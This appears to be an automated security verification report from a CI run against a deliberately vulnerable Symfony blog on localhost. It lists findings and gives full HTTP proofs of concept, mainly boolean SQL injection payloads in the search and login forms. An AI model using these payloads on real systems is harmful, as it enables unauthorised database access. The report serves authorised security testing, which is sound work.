# Verification report

- **Target:** http://127.0.0.1:32768 (local) · build unknown
- **Assessment:** /home/runner/work/appsec-analyzer-test/appsec-analyzer-test/.work/runs/vulnerable-symfony/standard/20270101-090501/assessment/appsec-assessment-vulnerable-symfony-standard.yaml · [the Analyzer's report](../assessment/appsec-assessment-vulnerable-symfony-standard.html)
- **Run:** 2027-01-01 10:21 CET · AppSec Verifier 0.1.2.dev0 (fa4efcb8, 2027-01-01) · model claude-sonnet-5 · effort low
- **Mode:** intrusive, writes allowed; what the test created stays on the target
- **Scope:** scope file of appsec-analyzer-test suite
- **Authorisation:** confirmed (ci-flag) at 2027-01-01 10:21 CET
- **Run plan:** made by the model before the first test, see [the plan](#run-plan)
- **Evidence:** the proofs of concept and screenshots may show target data; review before sharing.

## This run

- **Coverage** 12/12 scheduled findings started (100%) · 13/13 runs including variants
- **Undecided** 1 other (by attempt)
- **Confirmed in code, no runtime result** 3 other · 1 insufficient evidence (by attempt)
- **Weakness only in code, no runtime result** 3 other · 1 no progress · 1 limit reached · 1 insufficient evidence (by attempt)
- **Test agent** 94 model calls · 1086.23s · $1.7820 at API prices
- **Technical QA** 12 model calls · 146.42s · $0.4539 at API prices
- **Presentation** 8 model calls · 73.60s · $0.1391 at API prices
- **Evidence QA** 3 model calls · 29.70s · $0.1152 at API prices

## Summary

🟥 **2 verified** · 🟦 3 confirmed in code · ⚪ 6 weakness only · 🟨 1 undecided · 19 unsupported or incomplete · 31 of 31 findings selected · no rating changed

**Confirmed by assessment severity** 1 critical · 1 high

**Findings requiring review (3)**

- [T-002](#t-002) · Technical QA needs attention
- [T-025](#t-025) · Technical QA needs attention
- [T-014](#t-014) · 1 open evidence issue · Evidence review stopped

**Coverage gaps** 19 unsupported or incomplete

**Coverage by category**

| Category | Selected | Tested | Verified | Confirmed in code | Weakness only | Negative | Undecided | Blocked | Other untested |
| --- | --- | --- | --- | --- | --- | --- | --- | --- | --- |
| SQL injection | 2 | 2 | 1 | 1 | 0 | 0 | 0 | 0 | 0 |
| Command injection | 1 | 1 | 0 | 1 | 0 | 0 | 0 | 0 | 0 |
| Access control | 5 | 5 | 0 | 0 | 4 | 0 | 1 | 0 | 0 |
| Template injection | 1 | 1 | 0 | 0 | 1 | 0 | 0 | 0 | 0 |
| Cross-Site Scripting (XSS) | 1 | 1 | 0 | 0 | 1 | 0 | 0 | 0 | 0 |
| Server-Side Request Forgery (SSRF) | 1 | 1 | 0 | 1 | 0 | 0 | 0 | 0 | 0 |
| Path traversal | 1 | 1 | 1 | 0 | 0 | 0 | 0 | 0 | 0 |
| Other | 19 | 0 | 0 | 0 | 0 | 0 | 0 | 0 | 19 |

Negative covers tests that did not reproduce the weakness or were blocked by a control. Blocked findings lacked prerequisites or write permission. Verified includes findings shown without exploit. Confirmed in code covers findings the static analysis confirmed and the runtime test gave no result for. Weakness only covers findings the static analysis showed as a weakness without a self-standing exploit, where the runtime test gave no result.

### SQL injection · 1 of 2 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified** | [T-012](#t-012) · SQL injection in blog search — PostRepository.php:64 | 🔴 Critical | The response followed the Verifier's fresh control values for the declared input. |
| 🟦 Confirmed in code | [T-003](#t-003) · SQL injection in login credential lookup — UserRepository.php:74 | 🔴 Critical | Runtime test: no result. No proof: the test ran, but the true and false conditions got the same answer, so the answer does not show the injected condition. |

### Command injection · 0 of 1 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟦 Confirmed in code (2 locations) · Technical QA needs attention | [T-002](#t-002) · Shell command injection | 🔴 Critical | Runtime test: no result. Agent's assessment: The finding requires setting a custom HTTP Referer header on an unauthenticated GET / to inject shell metacharacters into the curl command at Analytics.php:32. |

### Access control · 0 of 5 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| ⚪ Weakness only | [T-005](#t-005) · Admin operations lack a role check — AdminController.php:32 | 🔴 Critical | Runtime test: no result. Agent stuck: the Verifier refused its steps repeatedly, the last a request this finding may not send. A new run may get further. |
| ⚪ Weakness only | [T-020](#t-020) · Missing ownership checks on user account routes — UserController.php:41 | 🟠 High | Runtime test: no result. No proof: only account-1 sent requests; the comparison with another account is missing. |
| ⚪ Weakness only | [T-028](#t-028) · Avatar deletion lacks ownership check — UserController.php:152 | 🟡 Medium | Runtime test: no result. No proof: only account-2 sent requests; the comparison with another account is missing. |
| ⚪ Weakness only · Technical QA needs attention | [T-025](#t-025) · Public phpinfo page — public/info.php:2 | 🟡 Medium | Runtime test: no result. No proof: the agent's confirmation failed the proof check: the request without credentials did not receive the identical answer account-1 received; an answer that changes between requests or name |
| 🟨 Undecided | [T-021](#t-021) · Admin actions without in-controller role check — AdminController.php:28 | 🟠 High | No proof: only account-1 sent requests; the comparison with another account is missing. |

### Template injection · 0 of 1 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| ⚪ Weakness only | [T-006](#t-006) · Server-side template injection — TemplateFromStringExtension.php:22 | 🔴 Critical | Runtime test: no result. Limit reached: the test agent's steps for this finding; raise them with --max-attempts. |

### Cross-Site Scripting (XSS) · 0 of 1 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| ⚪ Weakness only | [T-011](#t-011) · Stored XSS in post comments — post.html.twig:40 | 🟠 High | Runtime test: no result. Agent's assessment: The only evidenced write route for this finding, POST /post/{post}/comment, requires naming an existing post by its numeric id in the URL path. |

### Server-Side Request Forgery (SSRF) · 0 of 1 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟦 Confirmed in code | [T-017](#t-017) · SSRF — Avatar.php:18 | 🟠 High | Runtime test: no result. Agent's assessment: The only evidenced route for this finding, POST /user/avatar/url/{user}, requires the target user's numeric id in the URL path. |

### Path traversal · 1 of 1 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified** · 1 open evidence issue · Evidence review stopped | [T-014](#t-014) · Path traversal in legal content file read — BlogController.php:95 | 🟠 High | The response contained the content of the marker file. |

🟦 confirmed in code by the static analysis of AppSec Analyzer, without a result of the runtime test · ⚪ weakness only in the static analysis of AppSec Analyzer, without a result of the runtime test; its exploitability stays open · 🟥 verified, also without exploit · 🟧 undecided with supporting evidence · 🟨 undecided · ⬜ not verified: the tested requests did not show the weakness, which does not mean it is absent · ▫ not tested. Severity as in the assessment: 🔴 Critical, 🟠 High, 🟡 Medium, 🟢 Low.

### Not tested

| Finding | Severity | Why not tested |
| --- | --- | --- |
| <a id="t-004"></a>T-004 · Unsafe unserialize of USER_PREF cookie — UserPref.php:36 | 🔴 Critical | no test method for CWE-502 |
| <a id="t-007"></a>T-007 · Password change without current password or ownership — UserController.php:41 | 🟠 High | no test method for CWE-620 |
| <a id="t-008"></a>T-008 · Reset token mailed to attacker-chosen recipients — Mail.php:31 | 🟠 High | no test method for CWE-640 |
| <a id="t-009"></a>T-009 · Hardcoded default administrator credentials — BlogInitCommand.php:91 | 🟠 High | no test method for CWE-798 |
| <a id="t-010"></a>T-010 · Hardcoded trivial MySQL root password — docker-compose.yml:8 | 🟠 High | no test method for CWE-798 |
| <a id="t-013"></a>T-013 · Unrestricted avatar file upload — UserController.php:98 | 🟠 High | no test method for CWE-434 |
| <a id="t-015"></a>T-015 · Hardcoded weak database credentials and exposed port — Dockerfile:27 | 🟠 High | no test method for CWE-798 |
| <a id="t-016"></a>T-016 · Unsalted MD5 password hashing without strength policy — LoginController.php:106 | 🟠 High | no test method for CWE-916 |
| <a id="t-018"></a>T-018 · Hardcoded Secret in Compose Environment — docker-compose.yml:8 | 🟠 High | no test method for CWE-798 |
| <a id="t-019"></a>T-019 · MySQL port published on all host interfaces — docker-compose.yml:15 | 🟠 High | no test method for CWE-1327 |
| <a id="t-022"></a>T-022 · Mass assignment in user edit | 🟠 High | no test method for CWE-915 |
| <a id="t-030"></a>T-030 · Dependencies with known vulnerabilities | 🟠 High | no test method for CWE-1395 |
| <a id="t-001"></a>T-001 · Broken MD5/SHA-1 Hash Usage | 🟡 Medium | no test method for CWE-328 |
| <a id="t-023"></a>T-023 · Account enumeration — LoginController.php:78 | 🟡 Medium | no test method for CWE-204 |
| <a id="t-024"></a>T-024 · Unpinned Container Base Image — Dockerfile:1 | 🟡 Medium | no test method for CWE-1104 |
| <a id="t-026"></a>T-026 · Data or Admin Port Published on All Interfaces | 🟡 Medium | no test method for CWE-668 |
| <a id="t-027"></a>T-027 · Final Container Stage Lacks a Known Non-Root User — Dockerfile:1 | 🟡 Medium | no test method for CWE-250 |
| <a id="t-029"></a>T-029 · Deployment lacks browser or transport protections | 🟡 Medium | no test method for CWE-693 |
| <a id="t-031"></a>T-031 · Credentials stored in the source code | 🟡 Medium | no test method for CWE-798 |

## Tested findings

### SQL injection

<a id="t-012"></a>
#### 🟥 T-012 · SQL injection in blog search — PostRepository.php:64

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🔴 Critical, unchanged | CWE-89 · injection | not-reviewed | 2027-01-01 10:24 CET | [F-012](../assessment/appsec-assessment-vulnerable-symfony-standard.html#t-012) |

**What the test showed:** SQL injection through s, because a condition added to s changes what the database query returns.

- ✓ **Why this proves it:** A server that reads the input as a plain value gives a true and a false condition the same answer; here the answer followed whether the condition held. A slower answer alone never counts.
- ✓ **All steps:** baseline input, steps 17, 22: text present; true condition, steps 18, 20, 23, 25: text absent; false condition, steps 19, 21, 24, 26: text present. The Verifier generated the values at random.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `GET /search?s=nonexistentvrf6a628d14%27` | anonymous | 500, 1017 bytes |
| 4 | `GET /search?s=nonexistentvrf6a628d14%27%27` | anonymous | 200, 1302 bytes |
| 5 | `GET /search?s=nonexistentvrf6a628d14%22` | anonymous | 200, 1301 bytes |
| 6 | `GET /search?s=nonexistentvrf6a628d14%22%22` | anonymous | 200, 1302 bytes |
| 7 | `GET /search?s=nonexistentvrf6a628d14%60` | anonymous | 200, 1301 bytes |
| 8 | `GET /search?s=nonexistentvrf6a628d14%60%60` | anonymous | 200, 1302 bytes |
| 9 | `GET /search?s=nonexistentvrf6a628d14%27` | anonymous | 500, 1017 bytes |
| 10 | `GET /search?s=nonexistentvrf6a628d14%27%27` | anonymous | 200, 1302 bytes |
| 11 | `GET /search?s=nonexistentvrf6a628d14%22` | anonymous | 200, 1301 bytes |
| 12 | `GET /search?s=nonexistentvrf6a628d14%22%22` | anonymous | 200, 1302 bytes |
| 13 | `GET /search?s=nonexistentvrf6a628d14%60` | anonymous | 200, 1301 bytes |
| 14 | `GET /search?s=nonexistentvrf6a628d14%60%60` | anonymous | 200, 1302 bytes |
| **17** | `GET /search?s=nonexistentvrf6a628d14` | anonymous | 200, 1300 bytes |
| **18** | `GET /search?s=nonexistentvrf6a628d14%25%27+OR+%28423837%3D423837%29+--+` | anonymous | 200, 12703 bytes |
| **19** | `GET /search?s=nonexistentvrf6a628d14%25%27+OR+%28423837%3D427157%29+--+` | anonymous | 200, 1325 bytes |
| … | 7 more in the HAR file | | |

##### Evidence images

![Evidence image evidence/T-012-sql-injection-in-blog-search-http-1.png](evidence/T-012-sql-injection-in-blog-search-http-1.png)

![Evidence image evidence/T-012-sql-injection-in-blog-search-http-2.png](evidence/T-012-sql-injection-in-blog-search-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-012-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out mark 1, which is not in the answer shown of step 18; mark 2, which is not in the answer shown of step 19. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 22, 23, 24, 25, 26.

```text
Test agent's account: Unauthenticated attacker injects a boolean predicate into the s parameter of /search, which is concatenated directly into a raw SQL LIKE clause without escaping. True predicates return matching posts; false predicates return 'No post found.', proving the input controls query logic.
```

**Normal request · step 17** · `GET /search?s=nonexistentvrf6a628d14` as anonymous → 200, 1300 bytes

```text
Test agent: Baseline search with no match
Verifier's observation: text present: "No post found."
```

```http
GET /search?s=nonexistentvrf6a628d14 HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=UTF-8

<p>Search results for "nonexistentvrf6a628d14"</p>
```

**Attack · step 18** · `GET /search?s=nonexistentvrf6a628d14%25%27+OR+%28423837%3D423837%29+--+` as anonymous → 200, 12703 bytes

```text
Test agent: Injected true predicate via OR clause
Verifier's observation: text absent: "No post found."
```

```http
GET /search?s=nonexistentvrf6a628d14%' OR (423837=423837) --  HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=UTF-8

<p>Search results for "nonexistentvrf6a628d14%' OR (423837=423837) -- "</p>
```

**Outcome · step 19** · `GET /search?s=nonexistentvrf6a628d14%25%27+OR+%28423837%3D427157%29+--+` as anonymous → 200, 1325 bytes

```text
Test agent: Same input family, false predicate yields no results
Verifier's observation: text present: "No post found."
```

```http
GET /search?s=nonexistentvrf6a628d14%' OR (423837=427157) --  HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=UTF-8

<p>Search results for "nonexistentvrf6a628d14%' OR (423837=427157) -- "</p>
```

**Control · step 20** · `GET /search?s=nonexistentvrf6a628d14%25%27+OR+%28427157%3C%3E423837%29+--+` as anonymous → 200, 12704 bytes

```text
Test agent: Second predicate form, true, repeats result pattern
Verifier's observation: text absent: "No post found."
```

```http
GET /search?s=nonexistentvrf6a628d14%' OR (427157<>423837) --  HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=UTF-8

<p>Search results for "nonexistentvrf6a628d14%' OR (427157<>423837) -- "</p>
```

**Control · step 21** · `GET /search?s=nonexistentvrf6a628d14%25%27+OR+%28427157%3C%3E427157%29+--+` as anonymous → 200, 1326 bytes

```text
Test agent: Second predicate form, false, repeats no-results pattern
Verifier's observation: text present: "No post found."
```

```http
GET /search?s=nonexistentvrf6a628d14%' OR (427157<>427157) --  HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=UTF-8

<p>Search results for "nonexistentvrf6a628d14%' OR (427157<>427157) -- "</p>
```

**Normal request · step 22** (baseline input) · `GET /search?s=nonexistentvrf6a628d14` as anonymous → 200, 1300 bytes

```text
the selected text in the answer: yes
```

```http
GET /search?s=nonexistentvrf6a628d14 HTTP/1.1

HTTP/1.1 200 OK
set-cookie: USER_PREF=[admin-1 session]; expires=Sat, 01-Jan-2028 09:23:57 GMT; Max-Age=31536000
content-type: text/html; charset=UTF-8

[…][…]

    <div class="articles">
        
                            <p>⟦No post found.⟧</p>
            </div>
</div>
    </div>

    <div id="float-message" style="display: none">
    </div>

    <footer>
[…]
```

**Attack · step 23** (true condition) · `GET /search?s=nonexistentvrf6a628d14%25%27+OR+%28423837%3D423837%29+--+` as anonymous → 200, 12703 bytes

```text
input, decoded: nonexistentvrf6a628d14%' OR (423837=423837) -- 
the selected text in the answer: no
Compared with the false condition in step 24: same status 200; the answer differs (1325 → 12703 characters).
```

```http
GET /search?s=⟦nonexistentvrf6a628d14%25%27+OR+%28423837%3D423837%29+--+⟧ HTTP/1.1

HTTP/1.1 200 OK
set-cookie: USER_PREF=[admin-1 session]; expires=Sat, 01-Jan-2028 09:23:58 GMT; Max-Age=31536000
content-type: text/html; charset=UTF-8

Visible text: My Blog My super Blog Home Login Register Search Search results for "nonexistentvrf6a628d14%' OR (423837=423837) -- " Echoes of the Past: How Historical Fiction Influences Modern Culture Published on 02/12/2024 It is perhaps fair to say that volunteering conjures up feelings of helping those in need or taking time out of your own life to give back to socie... Read more Green Thumbs U
[…] excerpt; full record in HAR
```

**Attack · step 24** (false condition) · `GET /search?s=nonexistentvrf6a628d14%25%27+OR+%28423837%3D427157%29+--+` as anonymous → 200, 1325 bytes

```text
input, decoded: nonexistentvrf6a628d14%' OR (423837=427157) -- 
the selected text in the answer: yes
Compared with the normal request in step 17: same status 200; the answer differs (1300 → 1325 characters).
```

```http
GET /search?s=⟦nonexistentvrf6a628d14%25%27+OR+%28423837%3D427157%29+--+⟧ HTTP/1.1

HTTP/1.1 200 OK
set-cookie: USER_PREF=[admin-1 session]; expires=Sat, 01-Jan-2028 09:23:58 GMT; Max-Age=31536000
content-type: text/html; charset=UTF-8

[…][…]

    <div class="articles">
        
                            <p>⟦No post found.⟧</p>
            </div>
</div>
    </div>

    <div id="float-message" style="display: none">
    </div>

    <footer>
[…]
```

**Attack · step 25** (true condition, second form) · `GET /search?s=nonexistentvrf6a628d14%25%27+OR+%28427157%3C%3E423837%29+--+` as anonymous → 200, 12704 bytes

```text
input, decoded: nonexistentvrf6a628d14%' OR (427157<>423837) -- 
the selected text in the answer: no
Compared with the false condition, second form in step 26: same status 200; the answer differs (1326 → 12704 characters).
```

```http
GET /search?s=⟦nonexistentvrf6a628d14%25%27+OR+%28427157%3C%3E423837%29+--+⟧ HTTP/1.1

HTTP/1.1 200 OK
set-cookie: USER_PREF=[admin-1 session]; expires=Sat, 01-Jan-2028 09:23:58 GMT; Max-Age=31536000
content-type: text/html; charset=UTF-8

Visible text: My Blog My super Blog Home Login Register Search Search results for "nonexistentvrf6a628d14%' OR (427157 < >423837) -- " Echoes of the Past: How Historical Fiction Influences Modern Culture Published on 02/12/2024 It is perhaps fair to say that volunteering conjures up feelings of helping those in need or taking time out of your own life to give back to socie... Read more Green Thumb
[…] excerpt; full record in HAR
```

**Attack · step 26** (false condition, second form) · `GET /search?s=nonexistentvrf6a628d14%25%27+OR+%28427157%3C%3E427157%29+--+` as anonymous → 200, 1326 bytes

```text
input, decoded: nonexistentvrf6a628d14%' OR (427157<>427157) -- 
the selected text in the answer: yes
Compared with the normal request in step 17: same status 200; the answer differs (1300 → 1326 characters).
```

```http
GET /search?s=⟦nonexistentvrf6a628d14%25%27+OR+%28427157%3C%3E427157%29+--+⟧ HTTP/1.1

HTTP/1.1 200 OK
set-cookie: USER_PREF=[admin-1 session]; expires=Sat, 01-Jan-2028 09:23:58 GMT; Max-Age=31536000
content-type: text/html; charset=UTF-8

[…][…]

    <div class="articles">
        
                            <p>⟦No post found.⟧</p>
            </div>
</div>
    </div>

    <div id="float-message" style="display: none">
    </div>

    <footer>
[…]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/search` as code.
- **Test** — Recorded 22 HTTP responses, including responses to syntax-breaking and balanced inputs, true and false conditions.
- **Result** — The response followed the Verifier's fresh control values for the declared input.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /search
Responses  baseline 200, 1300 B; crafted 500 · 200 · 200, 12703 B · 200, 1325 B · 200, 12704 B · 200, 1326 B

the agent said: "The s parameter is concatenated unescaped into a LIKE clause; injecting a closing quote and boolean predicate should change whether results are returned, proving SQL injection."
```

</details>

Cross-run key `src/repository/postrepository.php|CWE-89` · files: `evidence/T-012-exchanges.json`, `evidence/T-012-poc.har`, `evidence/T-012-sql-injection-in-blog-search-http-1.png`, `evidence/T-012-sql-injection-in-blog-search-http-2.png` · [test details](#details-t-012)

<a id="t-003"></a>
#### 🟦 T-003 · SQL injection in login credential lookup — UserRepository.php:74

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🔴 Critical, unchanged | CWE-89 · injection | clear | 2027-01-01 10:23 CET | [F-003](../assessment/appsec-assessment-vulnerable-symfony-standard.html#t-003) |

Runtime test: no result. No proof: the test ran, but the true and false conditions got the same answer, so the answer does not show the injected condition.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **3** | `POST /login` | anonymous | 200, 1471 bytes |
| **4** | `POST /login` | anonymous | 200, 1471 bytes |
| **5** | `POST /login` | anonymous | 200, 1471 bytes |
| **6** | `POST /login` | anonymous | 200, 1471 bytes |
| **7** | `POST /login` | anonymous | 200, 1471 bytes |
| **8** | `POST /login` | anonymous | 200, 1471 bytes |
| **9** | `POST /login` | anonymous | 200, 1471 bytes |
| **10** | `POST /login` | anonymous | 200, 1471 bytes |
| **11** | `POST /login` | anonymous | 200, 1471 bytes |
| **12** | `POST /login` | anonymous | 200, 1471 bytes |
| **13** | `POST /login` | anonymous | 200, 1471 bytes |
| **14** | `POST /login` | anonymous | 200, 1471 bytes |
| **18** | `POST /login` | anonymous | 200, 1471 bytes |
| **19** | `POST /login` | anonymous | 200, 1471 bytes |
| **20** | `POST /login` | anonymous | 200, 1471 bytes |
| … | 8 more in the HAR file | | |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-003-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 18** (baseline input) · `POST /login` as anonymous → 200, 1471 bytes

```text
input, decoded: [credential+withheld]
the selected text in the answer: yes
```

```http
POST /login HTTP/1.1
content-type: application/x-www-form-urlencoded

password=⟦%5Bcredential+withheld%5D⟧&email=vrf7544f0e3%40test.com

HTTP/1.1 200 OK
set-cookie: USER_PREF=[admin-1 session]; expires=Sat, 01-Jan-2028 09:22:24 GMT; Max-Age=31536000
content-type: text/html; charset=UTF-8

[…][…]
        
<div class="message">
            <div class="flash flash-error">
            ⟦Invalid credentials⟧
        </div>
    
        </div>
    </div>

    <div id="float-message" style="display: none">
    </div>

[…]
```

**Normal request · step 23** (baseline input) · `POST /login` as anonymous → 200, 1471 bytes

```text
input, decoded: [credential+withheld]
the selected text in the answer: yes
```

```http
POST /login HTTP/1.1
content-type: application/x-www-form-urlencoded

password=⟦%5Bcredential+withheld%5D⟧&email=vrf7544f0e3%40test.com

HTTP/1.1 200 OK
set-cookie: USER_PREF=[admin-1 session]; expires=Sat, 01-Jan-2028 09:22:25 GMT; Max-Age=31536000
content-type: text/html; charset=UTF-8

[…][…]
        
<div class="message">
            <div class="flash flash-error">
            ⟦Invalid credentials⟧
        </div>
    
        </div>
    </div>

    <div id="float-message" style="display: none">
    </div>

[…]
```

**Attack · step 19** (true condition) · `POST /login` as anonymous → 200, 1471 bytes

```text
input, decoded: vrf7544f0e3@test.com'+AND+(124620=124620)+--+
input, decoded: [credential+withheld]
the selected text in the answer: yes
Compared with the false condition in step 20: same status 200, the identical answer, compared in code over the whole body.
```

```http
POST /login HTTP/1.1
content-type: application/x-www-form-urlencoded

password=⟦%5Bcredential+withheld%5D⟧&email=⟦vrf7544f0e3%40test.com%27+AND+%28124620%3D124620%29+--+⟧

HTTP/1.1 200 OK
set-cookie: USER_PREF=[admin-1 session]; expires=Sat, 01-Jan-2028 09:22:24 GMT; Max-Age=31536000
content-type: text/html; charset=UTF-8

[…][…]
        
<div class="message">
            <div class="flash flash-error">
            ⟦Invalid credentials⟧
        </div>
    
        </div>
    </div>

    <div id="float-message" style="display: none">
    </div>

[…]
```

**Attack · step 20** (false condition) · `POST /login` as anonymous → 200, 1471 bytes

```text
input, decoded: vrf7544f0e3@test.com'+AND+(124620=126029)+--+
input, decoded: [credential+withheld]
the selected text in the answer: yes
Compared with the normal request in step 18: same status 200, the identical answer, compared in code over the whole body.
```

```http
POST /login HTTP/1.1
content-type: application/x-www-form-urlencoded

password=⟦%5Bcredential+withheld%5D⟧&email=⟦vrf7544f0e3%40test.com%27+AND+%28124620%3D126029%29+--+⟧

HTTP/1.1 200 OK
set-cookie: USER_PREF=[admin-1 session]; expires=Sat, 01-Jan-2028 09:22:24 GMT; Max-Age=31536000
content-type: text/html; charset=UTF-8

[…][…]
        
<div class="message">
            <div class="flash flash-error">
            ⟦Invalid credentials⟧
        </div>
    
        </div>
    </div>

    <div id="float-message" style="display: none">
    </div>

[…]
```

**Attack · step 21** (true condition, second form) · `POST /login` as anonymous → 200, 1471 bytes

```text
input, decoded: vrf7544f0e3@test.com'+AND+(126029<>124620)+--+
input, decoded: [credential+withheld]
the selected text in the answer: yes
Compared with the false condition, second form in step 22: same status 200, the identical answer, compared in code over the whole body.
```

```http
POST /login HTTP/1.1
content-type: application/x-www-form-urlencoded

password=⟦%5Bcredential+withheld%5D⟧&email=⟦vrf7544f0e3%40test.com%27+AND+%28126029%3C%3E124620%29+--+⟧

HTTP/1.1 200 OK
set-cookie: USER_PREF=[admin-1 session]; expires=Sat, 01-Jan-2028 09:22:24 GMT; Max-Age=31536000
content-type: text/html; charset=UTF-8

[…][…]
        
<div class="message">
            <div class="flash flash-error">
            ⟦Invalid credentials⟧
        </div>
    
        </div>
    </div>

    <div id="float-message" style="display: none">
    </div>

[…]
```

**Attack · step 22** (false condition, second form) · `POST /login` as anonymous → 200, 1471 bytes

```text
input, decoded: vrf7544f0e3@test.com'+AND+(126029<>126029)+--+
input, decoded: [credential+withheld]
the selected text in the answer: yes
Compared with the normal request in step 18: same status 200, the identical answer, compared in code over the whole body.
```

```http
POST /login HTTP/1.1
content-type: application/x-www-form-urlencoded

password=⟦%5Bcredential+withheld%5D⟧&email=⟦vrf7544f0e3%40test.com%27+AND+%28126029%3C%3E126029%29+--+⟧

HTTP/1.1 200 OK
set-cookie: USER_PREF=[admin-1 session]; expires=Sat, 01-Jan-2028 09:22:24 GMT; Max-Age=31536000
content-type: text/html; charset=UTF-8

[…][…]
        
<div class="message">
            <div class="flash flash-error">
            ⟦Invalid credentials⟧
        </div>
    
        </div>
    </div>

    <div id="float-message" style="display: none">
    </div>

[…]
```

**Attack · step 24** (true condition) · `POST /login` as anonymous → 200, 1471 bytes

```text
input, decoded: vrf7544f0e3@test.com'+AND+(124620=124620)+--+
input, decoded: [credential+withheld]
the selected text in the answer: yes
Compared with the false condition in step 25: same status 200, the identical answer, compared in code over the whole body.
```

```http
POST /login HTTP/1.1
content-type: application/x-www-form-urlencoded

password=⟦%5Bcredential+withheld%5D⟧&email=⟦vrf7544f0e3%40test.com%27+AND+%28124620%3D124620%29+--+⟧

HTTP/1.1 200 OK
set-cookie: USER_PREF=[admin-1 session]; expires=Sat, 01-Jan-2028 09:22:25 GMT; Max-Age=31536000
content-type: text/html; charset=UTF-8

[…][…]
        
<div class="message">
            <div class="flash flash-error">
            ⟦Invalid credentials⟧
        </div>
    
        </div>
    </div>

    <div id="float-message" style="display: none">
    </div>

[…]
```

**Attack · step 25** (false condition) · `POST /login` as anonymous → 200, 1471 bytes

```text
input, decoded: vrf7544f0e3@test.com'+AND+(124620=126029)+--+
input, decoded: [credential+withheld]
the selected text in the answer: yes
Compared with the normal request in step 18: same status 200, the identical answer, compared in code over the whole body.
```

```http
POST /login HTTP/1.1
content-type: application/x-www-form-urlencoded

password=⟦%5Bcredential+withheld%5D⟧&email=⟦vrf7544f0e3%40test.com%27+AND+%28124620%3D126029%29+--+⟧

HTTP/1.1 200 OK
set-cookie: USER_PREF=[admin-1 session]; expires=Sat, 01-Jan-2028 09:22:25 GMT; Max-Age=31536000
content-type: text/html; charset=UTF-8

[…][…]
        
<div class="message">
            <div class="flash flash-error">
            ⟦Invalid credentials⟧
        </div>
    
        </div>
    </div>

    <div id="float-message" style="display: none">
    </div>

[…]
```

**Attack · step 26** (true condition, second form) · `POST /login` as anonymous → 200, 1471 bytes

```text
input, decoded: vrf7544f0e3@test.com'+AND+(126029<>124620)+--+
input, decoded: [credential+withheld]
the selected text in the answer: yes
Compared with the false condition, second form in step 27: same status 200, the identical answer, compared in code over the whole body.
```

```http
POST /login HTTP/1.1
content-type: application/x-www-form-urlencoded

password=⟦%5Bcredential+withheld%5D⟧&email=⟦vrf7544f0e3%40test.com%27+AND+%28126029%3C%3E124620%29+--+⟧

HTTP/1.1 200 OK
set-cookie: USER_PREF=[admin-1 session]; expires=Sat, 01-Jan-2028 09:22:25 GMT; Max-Age=31536000
content-type: text/html; charset=UTF-8

[…][…]
        
<div class="message">
            <div class="flash flash-error">
            ⟦Invalid credentials⟧
        </div>
    
        </div>
    </div>

    <div id="float-message" style="display: none">
    </div>

[…]
```

**Attack · step 27** (false condition, second form) · `POST /login` as anonymous → 200, 1471 bytes

```text
input, decoded: vrf7544f0e3@test.com'+AND+(126029<>126029)+--+
input, decoded: [credential+withheld]
the selected text in the answer: yes
Compared with the normal request in step 18: same status 200, the identical answer, compared in code over the whole body.
```

```http
POST /login HTTP/1.1
content-type: application/x-www-form-urlencoded

password=⟦%5Bcredential+withheld%5D⟧&email=⟦vrf7544f0e3%40test.com%27+AND+%28126029%3C%3E126029%29+--+⟧

HTTP/1.1 200 OK
set-cookie: USER_PREF=[admin-1 session]; expires=Sat, 01-Jan-2028 09:22:25 GMT; Max-Age=31536000
content-type: text/html; charset=UTF-8

[…][…]
        
<div class="message">
            <div class="flash flash-error">
            ⟦Invalid credentials⟧
        </div>
    
        </div>
    </div>

    <div id="float-message" style="display: none">
    </div>

[…]
```

**Step 3** · `POST /login` as anonymous → 200, 1471 bytes

```text
input, decoded: vrf7544f0e3@test.com'
engine error: no
```

```http
POST /login HTTP/1.1
content-type: application/x-www-form-urlencoded

password=⟦anything⟧&email=⟦vrf7544f0e3%40test.com%27⟧

HTTP/1.1 200 OK
set-cookie: USER_PREF=[admin-1 session]; expires=Sat, 01-Jan-2028 09:22:11 GMT; Max-Age=31536000
content-type: text/html; charset=UTF-8

Visible text: Login My super Blog Home Login Register Forgot password? Login Invalid credentials My super Blog - 2027 Legal notice
```

**Step 4** · `POST /login` as anonymous → 200, 1471 bytes

```text
input, decoded: vrf7544f0e3@test.com''
